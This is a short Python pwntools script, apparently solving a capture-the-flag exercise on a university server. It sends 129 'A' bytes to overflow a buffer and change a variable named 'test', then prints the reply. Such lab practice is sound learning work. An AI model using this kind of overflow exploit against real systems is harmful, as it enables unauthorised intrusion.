from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25151

io = remote(HOST, PORT)

banner = io.recvuntil(b"You win this game if you change variable test to a value different from 0.")

input = b"A" * 129
io.sendline(input)

response = io.recvall().decode()

print(response)
